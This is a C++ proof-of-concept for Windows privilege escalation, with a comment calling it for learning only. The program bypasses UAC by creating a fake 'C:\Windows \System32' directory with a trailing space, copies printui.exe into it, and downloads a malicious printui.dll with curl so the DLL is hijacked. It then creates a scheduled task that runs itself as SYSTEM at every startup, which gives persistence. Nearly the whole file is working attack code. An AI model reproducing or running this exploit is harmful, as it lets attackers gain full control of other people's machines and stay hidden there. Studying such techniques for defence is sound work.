#include <iostream>
#include <Windows.h>
#include <filesystem>
#include <exception>
#include <curl/curl.h>
#include <shellapi.h>
#include <chrono>
#include <thread>
#include <sddl.h>
#include <string>
#include <fstream>
#include <Lmcons.h>

//This is a PoC of a user to system level privilege escalation which uses broken paths to confuse dll loading of printui.exe to gain administrator privileges and then
// Jump from administrator to System privileges by creating a planned task in task schedular and adding it to the SYSTEM group
// Do NOT use this illegaly this is only for learning purposes

namespace fs = std::filesystem;




std::string GetOwnName()
{
	wchar_t buffer[MAX_PATH];
	GetModuleFileNameW(nullptr, buffer, MAX_PATH);

	int sizeNeeded = WideCharToMultiByte(
		CP_UTF8,
		0,
		buffer,
		-1,
		nullptr,
		0,
		nullptr,
		nullptr
	);

	std::string result(sizeNeeded - 1, '\0');

	WideCharToMultiByte(
		CP_UTF8,
		0,
		buffer,
		-1,
		result.data(),
		sizeNeeded,
		nullptr,
		nullptr
	);

	return result;
}

std::string selfName = GetOwnName();

std::string GetUsername()
{
	char username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;

	if (GetUserNameA(username, &username_len))
	{
		std::cout << "Username is: " << username << std::endl;
		return username;

	}
	else
	{
		std::cout << "Error: " << GetLastError() << std::endl;
		return "";
	}

}

bool WriteOwnPathForDll()
{
	std::string username = GetUsername();
	if (username.empty())
	{
		std::cout << "Couldnt find username, cant continue like that";
		return false;
	}
	std::string dirpath = "C:\\Users\\" + username + "\\temp";
	std::string filePath = dirpath + "\\path.txt";
	//Using createDirectory and checking if error occure
	if (!CreateDirectoryA(dirpath.c_str(), NULL))
	{
		DWORD error = GetLastError();
		//If the error is NOT already existed smth happened and we cant continue
		if (error != ERROR_ALREADY_EXISTS)
		{
			std::cout << "Couldnt create directory" << std::endl;
			return false;
		}
	}
	//Creating and opening file
	std::ofstream file(filePath);
	//Checking if file was opened and/or created successfully
	if (!file.is_open())
	{
		std::cout << "Couldnt open or create file" << std::endl;
		return false;
	}
	//Closing file
	file << selfName << std::endl;
	file.close();
	return true;
}

//Checking if we run with system privileges
bool IsRunningAsSystem()
{
	//Opening a handle to current process token
	HANDLE hToken = nullptr;
	if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken))
		return false;

	//Getting token information and buffersize, we get the correct buffer size by handing over an impossible buffer size(0) and then storing the returned actual size in bufferSize
	DWORD bufferSize = 0;
	GetTokenInformation(hToken, TokenUser, nullptr, 0, &bufferSize);
	if (GetLastError() != ERROR_INSUFFICIENT_BUFFER)
	{
		CloseHandle(hToken);
		return false;
	}

	//reservating buffer in heap
	TOKEN_USER* tokenUser = (TOKEN_USER*)malloc(bufferSize);
	if (!GetTokenInformation(hToken, TokenUser, tokenUser, bufferSize, &bufferSize))
	{
		free(tokenUser);
		CloseHandle(hToken);
		return false;
	}
	//converting the sid to string
	LPWSTR sidString = nullptr;
	if (!ConvertSidToStringSidW(tokenUser->User.Sid, &sidString))
	{
		free(tokenUser);
		CloseHandle(hToken);
		return false;
	}
	//if the sid string is equal to "S-1-5-18" it means the current is running as system the sid string of SYSTEM is the same on win10 and win11 so this check should work on both windows versions
	bool isSystem = false;
	if (wcscmp(sidString, L"S-1-5-18") == 0)
		isSystem = true;

	LocalFree(sidString);
	free(tokenUser);
	CloseHandle(hToken);

	return isSystem;
}

//Checking if this process is in the admin group
bool IsAdmin()
{
	BOOL isAdmin = FALSE;
	PSID adminGroup = nullptr;

	SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;

	if (AllocateAndInitializeSid(
		&ntAuthority,
		2,
		SECURITY_BUILTIN_DOMAIN_RID,
		DOMAIN_ALIAS_RID_ADMINS,
		0, 0, 0, 0, 0, 0,
		&adminGroup))
	{
		CheckTokenMembership(nullptr, adminGroup, &isAdmin);
		FreeSid(adminGroup);
	}

	return isAdmin == TRUE;
}

//Creating a new powershell process which we then use to create or own controlled System32 folder 
bool Create2ndSys(wchar_t cmd[])
{
	STARTUPINFO si = { sizeof(si) };
	PROCESS_INFORMATION pi;

	si.cb = sizeof(si);
	si.dwFlags = STARTF_USESHOWWINDOW;
	si.wShowWindow = SW_HIDE;


	//Creating a new powershell process with specific attributes
	if (CreateProcessW(nullptr, cmd, nullptr, nullptr, FALSE, CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi)) {

		WaitForSingleObject(pi.hProcess, INFINITE);

		CloseHandle(pi.hProcess);
		CloseHandle(pi.hThread);
		return true;

	}
	else
	{
		std::wcerr << L"Error while starting powershell: " << GetLastError() << std::endl;
		return false;
	}
}

//We copy printui.exe from the original System32 Folder to or new self controlled and owned System32
bool copyprintui()
{

	//Copying printui.exe into "broken" path
	std::wstring source = L"\\\\?\\C:\\Windows\\System32\\printui.exe";
	std::wstring target = L"\\\\?\\C:\\Windows \\System32\\printui.exe";

	//creating the broken path if it doesnt already exist, we use CreateDirectoryW cause other methods would remove the space after After "Windows"
	CreateDirectoryW(L"\\\\?\\C:\\Windows ", nullptr);
	CreateDirectoryW(L"\\\\?\\C:\\Windows \\System32", nullptr);

	//try to copy printui.exe into "broken" path
	if (CopyFileW(source.c_str(), target.c_str(), FALSE))
	{
		return true;
	}
	else
	{
		std::wcerr << L"Error while copying file: " << GetLastError() << std::endl;
		return false;
	}
}

size_t write_data(void* ptr, size_t size, size_t nmemb, FILE* stream)
{
	size_t written = fwrite(ptr, size, nmemb, stream);
	return written;
}

//installing an example dll from a github repo using curl that takes a program path and runs it when loaded (this program already writes its own path into the right path for the dll to execute this program again 
// and escelate privileges
bool installdll()
{
	CURL* curl;
	FILE* fp;
	CURLcode res;

	const char* url = "Download link of the dll"; //Put the download link to the dll here. You can also skip that by adding a .rc file that contains the dll's binary and write it to a dll in the path!
	const char* outfilename = R"(\\?\C:\Windows \System32\printui.dll)";

	curl = curl_easy_init();
	if (curl)
	{
		fopen_s(&fp, outfilename, "wb");
		if (!fp)
		{
			std::cerr << "Error: couldnt create file!" << std::endl;
			return false;
		}

		curl_easy_setopt(curl, CURLOPT_URL, url);

		curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);

		curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);

		curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_data);

		curl_easy_setopt(curl, CURLOPT_WRITEDATA, fp);

		curl_easy_setopt(curl, CURLOPT_VERBOSE, 1L);

		res = curl_easy_perform(curl);

		fclose(fp);
		curl_easy_cleanup(curl);

		if (res == CURLE_OK)
		{
			std::cout << "Download success: " << outfilename << std::endl;
		}
		else
		{
			std::cerr << "Download error: " << curl_easy_strerror(res) << std::endl;
			return false;
		}
	}
	return true;
}

//We are running printui.exe with a powershell process here
bool RunPrintUI(const wchar_t* path)
{
	//I did it more complicated than it needed to be, cause of a stupid mistake i made which i fixed here i forgot to remove the 4 backslashes 
	// before C: in const wchar_t* work dir and const_wchar* exepath which led to powershell executing printui.exe from the original System32 folder which is a thing we dont want, 
	// we set the the working dir to the broken path with printui.exe in it and then run it
	const wchar_t* exePath = L"\C:\\Windows \\System32\\printui.exe";
	const wchar_t* workDir = L"C:\\Windows \\System32";
	SHELLEXECUTEINFOW sei = { sizeof(sei) };
	sei.fMask = SEE_MASK_NOCLOSEPROCESS;
	sei.lpVerb = L"open";
	sei.lpFile = exePath;
	sei.lpDirectory = workDir;
	sei.nShow = SW_HIDE;

	if (ShellExecuteExW(&sei))
	{
		if (sei.hProcess != NULL)
		{
			WaitForSingleObject(sei.hProcess, INFINITE);
			CloseHandle(sei.hProcess);
		}
		return true;
	}
	else
	{
		std::wcerr << L"ShellExecuteEx failed. Error: " << GetLastError() << std::endl;
		return false;
	}
}

int main()
{

	//The main function.
	std::cout << "Starting UAC bypass..." << std::endl;

	if (IsAdmin())
	{
		//Self explenatory
		std::cout << "running as administrator... " << std::endl;
		std::cout << "checking if running as system" << std::endl;
		if (!IsRunningAsSystem())
		{
			//If not running as system we use privilege escalation by creating a new task in the SYSTEM group, before we create it we check if the task is already existing, if yes then we run it, if no, we create it.
			std::cout << "Not running as system...privilege escalation to SYSTEM" << std::endl;
			std::string taskname = "Test";
			std::string cmd = "schtasks /Query /TN \"" + taskname + "\" >nul 2>&1";
			int exec = std::system(cmd.c_str());

			if (exec == 0)
			{
				std::cout << "Task is already existing!";
				std::string run = R"(schtasks /Run /TN "Test")";
				system(run.c_str());
				return 0;
			}
			else
			{
				std::cout << "task doesnt exist..." << std::endl;
				std::string command =
					R"(schtasks /create /tn "Test" /tr ")" +
					selfName +
					R"(" /sc onstart /ru SYSTEM)";

				int rc = system(command.c_str());

				if (rc != 0)
				{
					std::cout << "Problem while creating...";
				}
				else
				{
					std::cout << "Task created!";
					std::string run = R"(scHtAsKs -Run -"tn" Test)";
					system(run.c_str());
				}

			}

		}
		else
		{
			//Trying to  create proof.txt in System32 path and then writing stuff in it
			std::string proofPath = "C:\\Windows\\System32\\proof.txt";
			std::ofstream proofofwrite(proofPath);
			if (!proofofwrite.is_open())
			{
				std::cout << "Couldnt create proof.txt, why ever idk" << std::endl;
				return 1;
			}
			proofofwrite << "Running as system" << std::endl;
			std::cout << "Running with System privileges! Task successfull" << std::endl;
			std::this_thread::sleep_for(std::chrono::seconds(30));
			return 0;
		}
	}

	//Creating the broken path using a powershell command and the rest explains itself by the cout output
	wchar_t cmd[] = L"powershell.exe -NoProfile -Command \"New-Item -Path \\\"\\\\?\\C:\\Windows \\System32\\\" -ItemType Directory\"";
	bool Worked = Create2ndSys(cmd);
	if (!Worked)
	{
		std::wcerr << L"[-]Failed to create second System32 Folder! Error: " << GetLastError() << std::endl;
		return 1;
	}
	std::cout << "[+]Successfully created 2nd system32" << std::endl;

	std::cout << "[*]Trying to copy printui into new system32..." << std::endl;
	bool successcopy = copyprintui();
	if (!successcopy)
	{
		std::cout << "[-]Couldnt copy printui to new directory";
		return 1;
	}
	std::cout << "[+]Successfully copied printui to new directory!";

	std::cout << "[*]Downloading infected printui.dll..." << std::endl;
	bool installed_dll = installdll();
	if (!installed_dll)
	{
		std::cout << "[-]Error while downloading infected printui.dll";
	}
	std::cout << "[+]Downloaded infected dll!" << std::endl;

	std::cout << "[*]Sharing path with printui.dll by writing into file" << std::endl;
	bool Didwritefile = WriteOwnPathForDll();
	if (!Didwritefile)
	{
		std::cout << "Couldnt write file: " << GetLastError() << std::endl;
		return 1;
	}
	std::cout << "[+]Successfully written path for dll to execute" << std::endl;


	std::cout << "[*] trying to Run printui with infected printui.dll" << std::endl;
	wchar_t runpath[] = LR"(C:\Windows \System32\printui.exe)";
	bool startprintuiexe = RunPrintUI(runpath);
	if (!startprintuiexe)
	{
		std::cout << "[-]Couldnt run printui.exe" << std::endl;
		return 1;
	}
	std::cout << "[+] Successfully started printui.exe with infected dll, your process is now running elevated!";

	return 0;
}